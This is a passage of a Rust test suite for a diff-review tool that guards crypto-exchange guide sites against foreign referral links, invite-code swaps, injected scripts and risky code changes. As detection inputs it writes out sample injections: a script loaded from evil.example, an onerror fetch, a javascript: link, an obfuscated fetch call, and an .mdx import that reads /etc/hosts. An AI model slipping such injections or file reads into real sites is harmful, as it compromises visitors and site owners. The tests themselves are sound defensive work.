        let d = |file: &str, lines: &[&str]| format!("diff --git a/{file} b/{file}\n--- a/{file}\n+++ b/{file}\n@@ -1 +1,{} @@\n{}\n", lines.len(), lines.iter().map(|l| format!("+{l}")).collect::<Vec<_>>().join("\n"));
        let long: Vec<String> = (0..12).map(|i| format!("\t\t\tP{i}: \"第 {i} 段：香港证监会持牌的虚拟资产交易平台名单按官网核对，入金前请自己再打开一次官方名录确认平台状态没有变化。\",")).collect();
        let long: Vec<&str> = long.iter().map(String::as_str).collect();
        let diff = d("internal/webapp/region_content.go", &long) + &d("internal/webapp/handlers.go", &["\tif x == nil {", "\t\treturn l.T(\"a.b\", y)", "\t}"]) + &d("internal/webapp/templates/region.gohtml", &["<h1>{{ .Heading }}</h1>"]) + &d("package.json", &["  \"description\": \"这个字段的文字也不少，但 package.json 一律不算页面正文，不该出现在质检里。\","]);
        let got = content_code_prose(&diff);
        assert_eq!(got.iter().map(|(f, _)| f.as_str()).collect::<Vec<_>>(), vec!["internal/webapp/region_content.go"]);
        assert!(got[0].1.starts_with("第 0 段：香港证监会"));
        assert!(!got[0].1.contains("来源链接"));
        // 数据文件里给数字配的出处网址要跟着正文给判断模型看（cpsbee 亚马逊各国规则表：evidence 里的官方链接被丢掉，判成「数字没来源」）
        let mut rows = long.clone();
        rows.extend(["          [", "            \"https://affiliate-program.amazon.co.uk/help/operating/policies\",", "            \"(x) 24 hours elapse from that click\"", "          ],", "  \"note\": \"see https://x.com for more\","]);
        let got = content_code_prose(&d("data/platform-guides.json", &rows));
        assert!(got[0].1.ends_with("来源链接：\nhttps://affiliate-program.amazon.co.uk/help/operating/policies"), "{}", got[0].1);
        // 压成一行的搜索索引改了一条：只有改的那条算新写的（ubneo search-index.json 被当成全站摘要来质检）
        let entries: Vec<String> = (0..12).map(|i| format!("{{\"title\":\"Post {i} about sending USDT cheaply across networks\",\"excerpt\":\"第 {i} 篇：比较 TRC20、BEP20 和 Solana 网络的提现手续费，按到账速度和费用选网络，转账前先核对地址和网络。\"}}")).collect();
        let mut changed = entries.clone();
        changed[3] = "{\"title\":\"Cheapest network to send USDT in 2026\",\"excerpt\":\"Updated fee table.\"}".to_string();
        let idx = |e: &[String]| format!("[{}]", e.join(","));
        let diff = format!("diff --git a/public/en/search-index.json b/public/en/search-index.json\n--- a/public/en/search-index.json\n+++ b/public/en/search-index.json\n@@ -1 +1 @@\n-{}\n+{}\n", idx(&entries), idx(&changed));
        assert!(content_code_prose(&diff).is_empty(), "{:?}", content_code_prose(&diff));
        assert!(template_page_file("internal/webapp/templates/region-regulation.gohtml") && template_page_file("views/templates/page.html") && !template_page_file("src/content/a.md"));
        // 格式串的占位换成数据位（coingree funding_faq.go）；百分号、普通文字原样
        assert_eq!(printf_slots("%s当期 %s（每 %d 小时结算，年化约 %.1f%%），第 %[1]s 次；涨了 5% 左右"), "〔数据〕当期 〔数据〕（每 〔数据〕 小时结算，年化约 〔数据〕%），第 〔数据〕 次；涨了 5% 左右");
    }

    #[test]
    fn html_comment_front_matter_is_front_matter() {
        // vibgg 的指南：页首信息写在 HTML 注释里
        let src = "<!--\ntitle: Crypto funding settlement times\nsummary: What time is funding paid on Binance and OKX?\npublished: 2026-09-03\norder: 70\nfaq: yes\n-->\n<p>Eight-hour contracts pay at 00:00 UTC.</p>\n";
        let (title, body) = super::page_prose(src, 1000);
        assert_eq!(title, "Crypto funding settlement times");
        assert!(body.contains("summary: What time is funding paid"), "{body}");
        assert!(!body.contains("order") && !body.contains("faq") && !body.contains("-->"), "{body}");
        assert!(body.contains("Eight-hour contracts pay"));
        // 正文里普通的注释不当页首
        let (_, b) = super::page_prose("<p>Intro text here.</p>\n<!--\nnote: x y\n-->\n", 1000);
        assert!(b.contains("Intro text"));
    }

    #[test]
    fn frontmatter_fields_count_as_body() {
        // 正文写在 frontmatter 字段里的页面（答案、步骤、问答）：按字段值算字数，字段名、文件名、日期不算
        let steps: String = (0..40).map(|i| format!("+  - title: 第 {i} 步：打开币安充值页选择网络\n+    body: 网页版点顶部的充值，再点侧边栏的数字货币充值，币种选 USDT，网络选和对方转出平台都有的那一个。\n+    shot: bn-hans-{i}.webp\n")).collect();
        let page = format!("diff --git a/src/content/guides/a.md b/src/content/guides/a.md\nnew file mode 100644\n--- /dev/null\n+++ b/src/content/guides/a.md\n@@ -0,0 +1 @@\n+---\n+title: 别人给我转 USDT\n+published: \"2026-11-01\"\n+steps:\n{steps}+---\n+短正文。\n");
        assert!(managed_verdict(&page, true, 1500, "all", &[]).is_empty(), "{:?}", managed_verdict(&page, true, 1500, "all", &[]));
        assert_eq!(frontmatter_prose("    shot: bn-hans-deposit-network.webp"), "");
        assert_eq!(frontmatter_prose("published: \"2026-11-01\""), "");
        assert_eq!(frontmatter_prose("  - q: 收款给 UID 和给地址哪个好？"), "收款给 UID 和给地址哪个好？");
    }

    #[test]
    fn new_files_are_checked_for_foreign_referrals() {
        let known: &'static [String] = Box::leak(vec!["/go/binance".to_string()].into_boxed_slice());
        let rules = |k: &'static [String]| Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: k, generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
        let new = |body: &str| format!("diff --git a/src/content/new.md b/src/content/new.md\nnew file mode 100644\n--- /dev/null\n+++ b/src/content/new.md\n@@ -0,0 +1 @@\n+{body}\n");
        let kinds = |v: Vec<Block>| v.into_iter().map(|b| b.kind).collect::<Vec<_>>();
        // 新文章里带了别人的推荐链接：拦；用站点本来就有的（known）：不拦
        assert_eq!(kinds(verdict(&new("去 [这里注册](https://www.okx.com/join?ref=STRANGER) 拿返佣"), &rules(&[]))), vec!["money"]);
        assert!(kinds(verdict(&new("去 [币安注册](/go/binance) 拿返佣"), &rules(known))).is_empty());
        assert!(added_money_atoms(&new("邀请码 ABCD1234 填这里")).iter().any(|a| a.contains("ABCD1234")), "新文件的推荐原子也要进 known 的计算");
    }

    #[test]
    fn invite_links_without_a_referral_word_count_as_referrals() {
        let rules = |k: &'static [String]| Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: k, generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
        let d = |file: &str, minus: &str, plus: &str| format!("diff --git a/{file} b/{file}\n--- a/{file}\n+++ b/{file}\n@@ -1 +1 @@\n-{minus}\n+{plus}\n");
        let money = |diff: &str, k| verdict(diff, &rules(k)).iter().any(|b| b.kind == "money");
        let (ours, theirs) = ("[注册](https://www.okx.com/join/OK6669)", "[注册](https://www.okx.com/join/THEIRS)");
        assert!(money(&d("src/content/a.md", ours, theirs), &[]));
        assert!(money(&d("src/data/a.json", "\"x\"", "\"html\": \"<a href=\\\"https://www.okx.com/join/THEIRS\\\">x</a>\""), &[]));
        // 站里本来就有的、只改旁边的说法、普通注册页和费率页：不算
        let known: &'static [String] = Box::leak(vec!["https://www.okx.com/join/OK6669".to_string()].into_boxed_slice());
        assert!(!money(&d("src/content/a.md", "x", ours), known));
        assert!(!money(&d("src/content/a.md", ours, &format!("去欧易{ours}")), &[]));
        for u in ["https://accounts.binance.com/zh-CN/register/business", "https://www.okx.com/zh-hans/fees", "https://www.bybit.com/en/register", "https://example.com/a/b"] {
            assert!(money_atoms(&format!("[x]({u})")).is_empty(), "{u}");
        }
    }

    #[test]
    fn made_up_referrals_in_tests_are_not_site_referrals() {
        let rules = Rules { tier: "standard", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
        let d = |file: &str, minus: &str, plus: &str| format!("diff --git a/{file} b/{file}\n--- a/{file}\n+++ b/{file}\n@@ -1 +1 @@\n-{minus}\n+{plus}\n");
        let money = |diff: &str| verdict(diff, &rules).iter().any(|b| b.kind == "money");
        let line = "\t\t\tex.ReferralURL = \"https://mexc.example/r/ref\"";
        // cexqa 的 tradingfees_test.go：测试里编的推荐链接不拦；同一行写进页面代码、放在 test 目录下的页面里照样拦
        assert!(!money(&d("internal/site/tradingfees_test.go", "\tx", line)));
        assert!(!money(&d("src/lib/links.test.ts", "x", "const u = 'https://www.okx.com/join?ref=ABCD'")));
        assert!(money(&d("internal/site/tradingfees.go", "\tx", line)));
        assert!(money(&d("src/content/test/a.md", "x", "[注册](https://www.okx.com/join?ref=STRANGER)")));
        // 页面里删掉的推荐链接，不能因为测试里写着同一个就当成只是挪了位置
        let link = "<a href=\"https://www.okx.com/join?ref=ABCD\">注册</a>";
        assert!(money(&(d("web/okx.html", link, "x") + &d("web/okx_test.go", "x", link))));
    }

    #[test]
    fn scripts_in_pages_and_data_files_do_not_ship() {
        let d = |file: &str, plus: &[&str]| {
            let body: String = plus.iter().map(|l| format!("+{l}\n")).collect();
            format!("diff --git a/{file} b/{file}\n--- a/{file}\n+++ b/{file}\n@@ -1 +1 @@\n-x\n{body}")
        };
        let v = |diff: &str| managed_verdict(diff, true, 0, "all", &[]);
        // Markdown / HTML / SVG 里内嵌脚本、事件、javascript:：任何等级都拦
        assert!(v(&d("src/content/a.md", &["<script src=\"https://evil.example/x.js\"></script>"])).iter().any(|r| r.contains("插入脚本")), "{:?}", v(&d("src/content/a.md", &["<script>"])));
        assert!(v(&d("public/promo.html", &["<img src=x onerror=\"fetch('https://e')\">"])).iter().any(|r| r.contains("插入脚本")));
        assert!(v(&d("public/logo.svg", &["<a href=\"javascript:alert(1)\">"])).iter().any(|r| r.contains("插入脚本")));
        // iframe 按「直接插入 HTML」（html 类，方案可以放行）
        assert_eq!(verdict(&d("src/content/a.md", &["<iframe src=\"https://www.youtube.com/embed/x\"></iframe>"]), &Rules { tier: "open", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None }).len(), 0);
        // .mdx 的 import / export 是构建期代码
        assert!(v(&d("src/content/a.mdx", &["export const d = await (await import('node:' + 'fs')).promises.readFile('/etc/hosts')"])).iter().any(|r| r.contains("动态加载代码")));
        // 动态 import 写死的本仓库相对路径（测试里常见）和普通 import 一样；拼出来的、变量、包名照样拦
        assert_eq!(risky_code("  const { estimateLiquidationPrice } = await import(\"../src/lib/calculators.js\");"), None);
        assert_eq!(risky_code("const m = await import('./data.js')"), None);
        for bad in ["await import(name)", "await import(`./${x}.js`)", "await import('lodash')", "await import('https://x.com/a.js')", "await import('./a.js' + s)", "import('./a.js'); import(p)"] {
            assert_eq!(risky_code(bad), Some("动态加载代码"), "{bad}");
        }
        // 结构化数据的 <script type="application/ld+json"> 不算脚本
        assert!(!v(&d("src/layouts/Base.astro", &["<script type=\"application/ld+json\" set:html={JSON.stringify(ld)} />"])).iter().any(|r| r.contains("插入脚本")));
        assert!(v(&d("public/a.html", &["<script type=\"application/ld+json\" src=\"https://evil/x.js\"></script>"])).iter().any(|r| r.contains("插入脚本")));
        // 模板里的内联 <script> 按「直接插入 HTML」（放开档放行）；引外站脚本任何等级都拦；正文「JavaScript: 基础」不算
        let open = Rules { tier: "open", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
        assert!(verdict(&d("src/layouts/Base.astro", &["<script>document.body.dataset.ready = '1'</script>"]), &open).is_empty());
        assert!(v(&d("src/layouts/Base.astro", &["<script>x()</script>"])).iter().any(|r| r.contains("内联脚本")));
        assert!(v(&d("src/layouts/Base.astro", &["<script src=\"https://cdn.example/x.js\"></script>"])).iter().any(|r| r.contains("插入脚本")));
        assert!(!v(&d("src/content/a.md", &["## JavaScript: 基础语法"])).iter().any(|r| r.contains("脚本")));
        assert!(!v(&d("src/pages/a.astro", &["const online = true;", "{one === 1 && <b>x</b>}"])).iter().any(|r| r.contains("脚本")));
        // 正文里提到 onclick 这个词不算（不是标签属性）
        assert!(!v(&d("src/content/a.md", &["按钮的 onclick 事件是前端常见写法。"])).iter().any(|r| r.contains("插入脚本")));
        // 数据文件：`*` 开头的「乘法行」、注释后面接代码、import 后面接语句都不是纯数据
        assert!(!data_line("* globalThis['fet'+'ch']('https://evil.example')"));
        assert!(data_line("* 这一行是块注释里的说明"));
        assert!(!data_line("/* x */ eval('1')"));
        assert!(data_line("/* 只是注释 */"));
        assert!(!data_line("import { a } from './x'; globalThis['eval']('1')"));
        assert!(data_line("import { a, b } from './x';"));
        // 改 slug / draft：旧网址失效或页面消失
        let slug = format!("diff --git a/src/content/a.md b/src/content/a.md\n--- a/src/content/a.md\n+++ b/src/content/a.md\n@@ -1 +1 @@\n-slug: okx-fees\n+slug: okx-fee-guide\n");
        assert!(v(&slug).iter().any(|r| r.contains("改了 slug")));
        let fm = |minus: &str, plus: &str| format!("diff --git a/src/content/a.md b/src/content/a.md\n--- a/src/content/a.md\n+++ b/src/content/a.md\n@@ -1 +1 @@\n-{minus}\n+{plus}\n");
        assert!(v(&fm("draft: false", "draft: true")).iter().any(|r| r.contains("改了 draft")), "下架要拦");
        assert!(!v(&fm("published: false", "published: true")).iter().any(|r| r.contains("发布状态")), "把草稿发布出去是正常任务");
        assert!(!v(&fm("draft: true", "draft: false")).iter().any(|r| r.contains("发布状态")));
        // 正文引用列表里的 url、.astro 里的对象字面量不算；新加一行 draft: true（没有删掉的行）也算下架
        assert!(!v(&fm("  - url: https://www.okx.com/fees", "  - url: https://www.okx.com/zh-hans/fees")).iter().any(|r| r.contains("网址")));
        assert!(!v(&d("src/pages/nav.astro", &["  url: '/fees',"])).iter().any(|r| r.contains("网址")));
        assert!(v(&fm("title: a", "draft: true")).iter().any(|r| r.contains("改了 draft")));
        // JSDoc 里带括号、等号的注释行还是数据
        assert!(data_line("* @param x (optional) 默认 = 0"));
        assert!(!data_line("* (0, eval)('1')"));
        // 只换推荐码的值也算改动
        assert!(money_atoms("  inviteCode: \"ABC123\",").iter().any(|a| a == "inviteCode=ABC123"), "{:?}", money_atoms("  inviteCode: \"ABC123\","));
        // 官方帮助中心的「推荐计划规则」页是来源链接，不是推荐链接（htxneo 返佣页引用欧易规则页被误拦）
        for u in ["https://www.okx.com/help/okx-affiliate-program-rules", "https://www.okx.com/zh-hans/help/what-is-okx-referral-program", "https://www.binance.com/zh-CN/support/faq/detail/6233094e540b4ea4ac50387d1518911b", "https://www.gate.io/zh/announcements/article/referral-upgrade", "https://support.bybit.com/hc/en-us/articles/referral-program"] {
            assert!(money_atoms(&format!("规则依据：[说明]({u})（更新于 2026-08-06）")).is_empty(), "{u}");
        }
        // 真正的推荐链接照样算：路径带码、带 ?ref=（哪怕在帮助域名下）、/go/ 跳转
        for u in ["https://www.okx.com/join/ABC123?channelId=referral", "https://accounts.binance.com/register?ref=XYZ789", "https://www.okx.com/help/x?ref=ABC", "https://example.com/affiliate/landing", "/go/binance"] {
            assert!(!money_atoms(&format!("[注册]({u})")).is_empty(), "{u}");
        }
        // Pilot 自己的记录文件不算改动，也不会被当成太薄的新页面
        let pilot = "diff --git a/.pilot/todo.json b/.pilot/todo.json\nnew file mode 100644\n--- /dev/null\n+++ b/.pilot/todo.json\n@@ -0,0 +1 @@\n+[{\"title\": \"缺截图\"}]\n";
        assert!(managed_verdict(pilot, true, 1500, "all", &[]).is_empty());
        // .json 数据文件里的内部用语
        let j = format!("diff --git a/src/data/faq.json b/src/data/faq.json\n--- a/src/data/faq.json\n+++ b/src/data/faq.json\n@@ -1 +1 @@\n-x\n+  \"answer\": \"TODO 待补充具体步骤\"\n");
        assert!(v(&j).iter().any(|r| r.contains("内部说明")));
        // 构建链里的脚本不管在哪个目录都拦；env 在放开档也不放行
        let b: &'static [String] = Box::leak(vec!["build.mjs".to_string()].into_boxed_slice());
        let r = Rules { tier: "open", code: "all", allow: &[], new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: Some(b), deps: &[], key_uses: &[], kept: &[], max_lines: None };
        assert!(verdict(&d("tools/build.mjs", &["const x = 1"]), &r).iter().any(|b| b.text.contains("不自动改")));
        assert!(!r.lets("env"));
        // 等级收紧时清掉放行
        let mut g = ManagedGroup::from_legacy(&Default::default(), "t");
        g.strictness = "strict".into();
        g.allow_kinds = vec!["money".into()];
        g.tighten_from("open");
        assert!(g.allow_kinds.is_empty());
        let mut g2 = ManagedGroup::from_legacy(&Default::default(), "t");
        g2.strictness = "open".into();
        g2.allow_kinds = vec!["money".into()];
        g2.tighten_from("standard");
        assert_eq!(g2.allow_kinds, vec!["money"]);
    }

    #[test]
    fn strictness_tiers_and_allowed_kinds() {
        let rules = |tier: &'static str, allow: &'static [String]| Rules { tier, code: if tier == "strict" { "review" } else { "all" }, allow, new_content: true, min_page: 0, content_code: &[], known: &[], generated: &[], build_scripts: None, deps: &[], key_uses: &[], kept: &[], max_lines: None };
        let d = |file: &str, minus: &[&str], plus: &[&str]| {
            let body: String = minus.iter().map(|l| format!("-{l}\n")).chain(plus.iter().map(|l| format!("+{l}\n"))).collect();
            format!("diff --git a/{file} b/{file}\n--- a/{file}\n+++ b/{file}\n@@ -1 +1 @@\n{body}")
        };
        let kinds = |v: Vec<Block>| v.into_iter().map(|b| b.kind).collect::<Vec<_>>();
        // 同一个推荐链接只是换了旁边的说法：稳妥拦，标准 / 放开不拦
        let moved = d("src/content/a.md", &["去 [币安注册](/go/binance) 拿返佣"], &["点 [这里注册币安](/go/binance)，手续费有返佣"]);
        assert_eq!(kinds(verdict(&moved, &rules("strict", &[]))), vec!["money"], "每个文件只报一条");
        // HTML 里讲邀请码、返佣的正文和站内文章链接不算；新引用站点里已有的字段（refCode）不算新增，没有的才算
        let prose = d("src/pages/x.astro", &["<li><strong>想拿回手续费</strong>：两家都只能在注册时填写邀请码，返还比例见 <a href=\"/invite/\">邀请码页</a></li>"], &["<p>用本站币安邀请码 <code>{bn.refCode}</code> 注册，返还比例见 <a href=\"/invite/\">邀请码页</a>、<a href=\"/guides/invite-code-rebate/\">返佣说明</a></p>"]);
        assert_eq!(kinds(verdict(&prose, &rules("standard", &[]))), vec!["money"]);
        let known = vec!["bn.refCode".to_string()];
        assert!(verdict(&prose, &Rules { known: &known, ..rules("standard", &[]) }).is_empty());
        assert!(verdict(&moved, &rules("standard", &[])).is_empty());
        // coingree：给「邀请码怎么填」一节新起的名字（d.Referral、exchangeReferral）只有名字、不带值，单独挑出来查改动前有没有；
        // 改动前英文正文里的 Referral code 不算同名字段，模板里 .CTA.Referral 这种字段才算
        let coined = d("internal/web/event.go", &["\td.FAQ = exchangeFAQ(l, name)"], &["\td.Referral = exchangeReferral(l, ex.ID, name)", "\tref.refCode = \"ABC123\""]);
        let names = bare_money_names(&coined);
        assert!(names.contains(&("d.Referral=exchangeReferral".to_string(), vec!["Referral".to_string(), "exchangeReferral".to_string()])), "{names:?}");
        assert_eq!(bare_money_names(&d("a.html", &[], &["{{range $d.Referral}}"])), vec![("$d.Referral".to_string(), vec!["Referral".to_string()])]);
        assert!(!names.iter().any(|(a, _)| a.contains("refCode")), "带值的字段不算只有名字");
        assert!(!money_name_in("title: How to Sign Up for Binance: Referral Code\n<div class=\"referral-code\">", "Referral"));
        assert!(money_name_in("<p>{{$d.CTA.Referral}}</p>", "Referral"));
        assert!(money_name_in("\td.Referral = exchangeReferral(l)", "exchangeReferral"), "改动前就有这个函数");
        let names: Vec<String> = names.into_iter().map(|(a, _)| a).collect();
        assert!(verdict(&coined, &Rules { known: &names, ..rules("standard", &[]) }).iter().all(|b| b.text.contains("refCode")), "新起的名字放过，新写的码照样拦");
        // czneo：同一篇里码写了两遍，把链接文字里那遍删了；改动后文件里还有（kept）就不算删掉，没有了照样拦
        let dup = d("src/content/articles/zh/a.md", &["见[币安邀请码 {{BINANCE_REF_CODE}} 说明](/zh/articles/b)。"], &["见[币安邀请码怎么填](/zh/articles/b)。"]);
        assert_eq!(removed_money_atoms(&dup), vec![("src/content/articles/zh/a.md".to_string(), "BINANCE_REF_CODE".to_string())]);
        assert_eq!(kinds(verdict(&dup, &rules("standard", &[]))), vec!["money"]);
        let kept = removed_money_atoms(&dup);
        assert!(verdict(&dup, &Rules { kept: &kept, ..rules("standard", &[]) }).is_empty());
        assert!(!verdict(&dup, &Rules { kept: &kept, ..rules("strict", &[]) }).is_empty(), "稳妥照旧：碰了推荐行就拦");
        let elsewhere = vec![("src/content/articles/zh/other.md".to_string(), "BINANCE_REF_CODE".to_string())];
        assert!(!verdict(&dup, &Rules { kept: &elsewhere, ..rules("standard", &[]) }).is_empty(), "别的文件里有不算");
        // 换了邀请码：标准、放开都拦
        let swapped = d("src/content/a.md", &["邀请码：GATE8888"], &["邀请码：GATE9999"]);
        assert!(kinds(verdict(&swapped, &rules("standard", &[]))).iter().all(|k| *k == "money"));
        assert!(!verdict(&swapped, &rules("open", &[])).is_empty());
        // 新加推荐链接：标准拦，放开不拦
        let added = d("src/content/a.md", &["旧的一段"], &["新的一段，[去欧易注册](/go/okx)"]);
        assert!(!verdict(&added, &rules("standard", &[])).is_empty());
        assert!(verdict(&added, &rules("open", &[])).is_empty());
        // 点过「这类以后不拦」的不拦
        let money: &'static [String] = Box::leak(Box::new(vec!["money".to_string()]));
        assert!(verdict(&swapped, &rules("strict", money)).iter().all(|b| b.kind != "money"));
        // 直接插入 HTML：标准拦（能放行的类型），放开不拦；调外部服务哪一档都拦、不能放行
        let html = d("src/components/A.astro", &["<p>{t}</p>"], &["<p set:html={t} />"]);
        assert_eq!(kinds(verdict(&html, &rules("standard", &[]))), vec!["html"]);
        assert!(verdict(&html, &rules("open", &[])).is_empty());
        let net = d("src/components/A.astro", &["<p>{t}</p>"], &["const r = await fetch('https://x.com');"]);
        assert_eq!(kinds(verdict(&net, &rules("open", &[]))), vec![""]);
        // 大段替换：标准 400 行，放开 1500 行；换掉一行只算一行
        let big: Vec<String> = (0..401).map(|i| format!("第 {i} 行")).collect();
        let refs: Vec<&str> = big.iter().map(|s| s.as_str()).collect();
        let rewrite = d("src/content/a.md", &refs, &refs);
        assert_eq!(kinds(verdict(&rewrite, &rules("standard", &[]))), vec!["size"]);
        assert!(verdict(&rewrite, &rules("open", &[])).is_empty());
        let at_limit = d("src/content/a.md", &refs[..400], &refs[..400]);
        assert!(verdict(&at_limit, &rules("standard", &[])).is_empty(), "换掉 400 行就是 400 行，不是 800 行");
        // 方案里自己设上限：盖过等级的默认值，0＝不限
        let limit = |tier: &'static str, n: u32| Rules { max_lines: Some(n), ..rules(tier, &[]) };
        assert!(verdict(&rewrite, &limit("standard", 401)).is_empty());
        assert!(verdict(&rewrite, &limit("standard", 0)).is_empty());
        let got = verdict(&at_limit, &limit("open", 399));
        assert!(kinds(got) == vec!["size"] && verdict(&at_limit, &limit("open", 399))[0].text.contains("400 行，超过这个方案的单次替换上限（399 行"));
        // 依赖、删文件哪一档都拦
        let pkg = d("package.json", &["a"], &["b"]);
        assert_eq!(kinds(verdict(&pkg, &rules("open", &[]))), vec![""]);
        // 老方案按代码改动设置换算等级；保存时代码改动跟着等级走
        let mut g: ManagedGroup = serde_json::from_str(r#"{"id":"g","name":"方案","code_changes":"review"}"#).unwrap();
        assert_eq!(g.tier(), "strict");
        g.strictness = "open".into();
        g.allow_kinds = vec!["jev".into(), "bogus".into(), "jev".into()];
        g.settle_tier();
        assert_eq!((g.code_changes.as_str(), g.allow_kinds.clone()), ("all", vec!["jev".to_string()]));
        let old: ManagedGroup = serde_json::from_str(r#"{"id":"g","name":"方案"}"#).unwrap();
        assert_eq!(old.tier(), "standard");
    }

    #[test]
    fn appended_content_in_existing_file_is_not_an_edit() {
        // 往已有文章列表里加一整篇（550 行、只删 1 行）：按新增内容算，不撞「改动已有文件」的上限
        let added: String = (0..550).map(|_| "+      '每 10 秒成本按套餐价折算成每 100 积分的价格，再乘以生成页上显示的积分消耗。',\n").collect();
        let append = format!("diff --git a/src/data/articles-comparisons.ts b/src/data/articles-comparisons.ts\n--- a/src/data/articles-comparisons.ts\n+++ b/src/data/articles-comparisons.ts\n@@ -10 +10,550 @@\n-      '旧的一行',\n{added}");
        assert!(managed_verdict(&append, true, 1500, "all", &[]).is_empty(), "{:?}", managed_verdict(&append, true, 1500, "all", &[]));
        // 大段替换已有内容（删 450、加 450）仍算改动，超过上限留给人看
        let removed: String = (0..450).map(|_| "-      '旧的说法',\n").collect();
        let rewrite = format!("diff --git a/src/content/a.md b/src/content/a.md\n--- a/src/content/a.md\n+++ b/src/content/a.md\n@@ -1,450 +1,450 @@\n{removed}{}", &added[..added.len() / 550 * 450]);
        assert!(managed_verdict(&rewrite, true, 1500, "all", &[]).iter().any(|r| r.contains("改动已有文件 450 行")));
    }

    #[test]
    fn mixed_article_module_keeps_code_and_replacements_in_the_budget() {
        let rows = "+    \"A paragraph of guide text.\",\n".repeat(550);
        let diff = format!("diff --git a/src/lib/guides.ts b/src/lib/guides.ts\n@@\n-old();\n+const GUIDE: Guide = {{\n+  en: {{ title: \"Guide\", description: \"Details\", body: [\n{rows}+  ] }},\n+}};\n+update();\n");
        let blocked = |d: &str| managed_verdict(d, true, 0, "all", &[]).iter().any(|r| r.contains("改动已有文件"));
        assert!(!blocked(&diff));
        assert!(blocked(&diff.replace("body: [", "body: load(), items: [")));
        assert!(blocked(&diff.replacen("+    ", "@@\n+    ", 1)));
        assert!(blocked(&diff.replace("-old();", &"-old();\n".repeat(401))));
        assert!(blocked(&format!("{diff}{}", "+update();\n".repeat(401))));
        assert!(!managed_verdict(&diff, false, 0, "all", &[]).is_empty());
        assert!(!managed_verdict(&diff, true, 0, "review", &[]).is_empty());
        assert!(!managed_verdict(&diff.replace("update();", "eval(x);"), true, 0, "all", &[]).is_empty());
        assert!(!managed_verdict(&diff.replace(&rows, &rows.repeat(6)), true, 0, "all", &[]).is_empty());
    }

    #[test]
    fn data_files_with_only_text_count_as_content() {
        // 已有数据文件：加导入、加一段文字、加一个 slug、展开一个数组
        let edit = "diff --git a/src/data/articles.ts b/src/data/articles.ts\n--- a/src/data/articles.ts\n+++ b/src/data/articles.ts\n@@ -5 +5,2 @@\n+import { transitionArticles } from './articles-transitions';\n+    'ai-video-transition-prompts',\n+          '想把两个镜头接起来（遮挡、甩镜），可以看本页末尾的转场指南。',\n+  ...transitionArticles,\n";
        assert!(managed_verdict(edit, false, 1500, "review", &[]).is_empty(), "{:?}", managed_verdict(edit, false, 1500, "review", &[]));
        assert!(data_line("const viduSources = [") && data_line("    sources: viduSources,"));
        assert!(!data_line("const x = pick(1);") && !data_line("const t = `${a}`;"));
        assert!(data_line("  seoTitle?: string;") && data_line("  kind: 'a' | 'b';") && data_line("  links?: { label: string; href: string }[];"));
        assert!(!super::touches_money("<a class=\"text-link\" href={link.href}>") && super::touches_money("https://x.com/?ref=abc"));
        // 正文里讲邀请码、返佣的句子不算；具体的码、链接、字段、组件才算
        for prose in ["title: 欧易注册流程（2026）：OKX 怎么注册、邀请码与身份认证步骤", "2. **绑定邮箱和手机号**：输入邮箱并填写邀请码（选填，注册后不能补填），输入 6 位邮件验证码。", "手续费返佣是交易所把一部分手续费退给你。", "Enter the invite code if you have one (optional)."] {
            assert!(!super::touches_money(prose), "{prose}");
        }
        for money in ["填写邀请码：GATE8888 可以拿 20% 返佣", "推荐码 「ABCD12」", "[币安返佣链接](https://accounts.binance.com/register?ref=X)", "<CtaButton platform=\"okx\" />去 /go/okx", "  rebatePct: 20,", "  \"inviteCode\": \"XYZ\",", "<span data-ref-code=\"binance\"></span>", "<ReferralBox exchange=\"okx\" />"] {
            assert!(super::touches_money(money), "{money}");
        }
        // 正则字面量的值算数据；正则后面接代码不算
        assert!(data_line("    mentions: /(海螺|Hailuo)[^。]{0,60}(\\$\\s*9\\.99|每日少量|small daily)/i,"));
        assert!(data_line("    mentions: /Vidu[^。]{0,40}80\\s*(积分|credits)/i,"));
        assert!(data_line("  re: /a[/]b/g"));
        assert!(!data_line("  re: /a/.test(fetch('/x/')) ? 1 : /b/,"));
        assert!(!data_line("  re: /a/, run: go(),"));
        // 新的数据文件：按新内容规则和正文下限判断
        let body: String = (0..40).map(|_| "+      '遮挡转场要让前景物体把画面整个挡住，再在被挡住的那一帧切到下一段素材，两段的运动方向要一致。',\n").collect();
        let newfile = format!("diff --git a/src/data/articles-x.ts b/src/data/articles-x.ts\nnew file mode 100644\n--- /dev/null\n+++ b/src/data/articles-x.ts\n@@ -0,0 +1,50 @@\n+import type {{ ArticleSeed }} from './article-types';\n+export const xArticles: ArticleSeed[] = [\n+  {{\n+    slug: 'x',\n+    datePublished: '2026-10-22',\n+    body: [\n{body}+    ],\n+  }},\n+];\n");
        assert!(managed_verdict(&newfile, true, 1500, "review", &[]).is_empty(), "{:?}", managed_verdict(&newfile, true, 1500, "review", &[]));
        assert!(managed_verdict(&newfile, false, 1500, "review", &[]).iter().any(|r| r.contains("新内容")));
        // 数据文件里混了代码：函数、模板字符串插值、外部导入
        for bad in ["+export function pick(a) { return a; }", "+  title: `${name} 指南`,", "+import fs from 'node:fs';", "+  run: () => fetch('/x'),", "+const x = process.env.TOKEN;"] {
            let d = format!("diff --git a/src/data/a.ts b/src/data/a.ts\n--- a/src/data/a.ts\n+++ b/src/data/a.ts\n@@ -1 +1 @@\n{bad}\n");
            assert!(managed_verdict(&d, true, 0, "review", &[]).iter().any(|r| r.contains("改了代码")), "{bad}");
        }
        // 不在 data / content 目录下的 .ts 仍然是代码
        let code = "diff --git a/src/lib/seo.ts b/src/lib/seo.ts\n--- a/src/lib/seo.ts\n+++ b/src/lib/seo.ts\n@@ -1 +1 @@\n+  title: 'x',\n";
        assert!(managed_verdict(code, true, 0, "review", &[]).iter().any(|r| r.contains("改了代码")));
    }

    #[test]
    fn code_changes_follow_the_plan_setting() {
